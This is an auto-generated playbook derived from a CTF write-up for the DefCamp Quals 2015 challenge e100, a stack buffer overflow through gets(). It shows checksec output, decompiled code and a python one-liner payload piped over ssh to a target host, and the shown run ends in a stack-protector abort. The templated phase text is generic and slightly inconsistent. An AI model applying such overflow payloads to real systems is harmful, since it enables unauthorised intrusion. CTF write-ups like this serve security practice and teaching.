# sudhackar

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-70AF65655DCB0B7E`
> Repository: ByteBandits/writeups
> Original path: defcamp-quals-2015/exploit/e100/sudhackar/README.md
> Source: https://github.com/ByteBandits/writeups/blob/dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778/defcamp-quals-2015/exploit/e100/sudhackar/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Defcamp Quals 2015
**Difficulty:** 

## Description

Public defcamp quals 2015 write-up for sudhackar.

## Concept

Reproduce the documented solution for sudhackar and recover the flag.

## Objective

Reproduce the documented solution for sudhackar and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 3/4 snippets parsed; none executed.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, gdb, checksec, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
file e100.bin
e100.bin: ELF 32-bit LSB executable, Intel 80386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, for GNU/Linux 2.6.24, BuildID[sha1]=4410355efef2e99ac54e4028dba1b3e40d055fee, stripped
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
gdb-peda$ checksec
CANARY    : ENABLED
FORTIFY   : disabled
NX        : ENABLED
PIE       : disabled
RELRO     : Partial
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```c
function sub_80484fd {
    var_C = *0x14;
    printf("Enter password: ");
    gets(var_2C);
    if (arg0 == 0xbadb0169) {
            system("cat flag");
    }
    else {
            for (var_30 = 0x0; var_30 < strlen(var_2C); var_30 = var_30 + 0x1) {
                    *(int8_t *)(var_30 + var_2C) = arg0 ^ *(int8_t *)(var_30 + var_2C) & 0xff;
            }
            printf("Your new secure password is: ");
            printf(var_2C);
    }
    eax = var_C ^ *0x14;
    COND = eax == 0x0;
    if (!COND) {
            eax = __stack_chk_fail();
    }
    return eax;
}
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
0x804851b:	lea    eax,[ebp-0x2c]
   0x804851e:	mov    DWORD PTR [esp],eax
=> 0x8048521:	call   0x80483a0 
   0x8048526:	cmp    DWORD PTR [ebp+0x8],0xbadb0169
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```bash
python -c "print 'A'*52+'\xba\xdb\x01\x69'[::-1]" | ssh -i id_rsa_e100 dctf@{target_ip}
Pseudo-terminal will not be allocated because stdin is not a terminal.

Enter password: *** stack smashing detected ***: /home/dctf/e100 terminated
```

## Source

- Repository: `ByteBandits/writeups`
- Path: `defcamp-quals-2015/exploit/e100/sudhackar/README.md`
- Commit: `dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778`
- URL: https://github.com/ByteBandits/writeups/blob/dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778/defcamp-quals-2015/exploit/e100/sudhackar/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
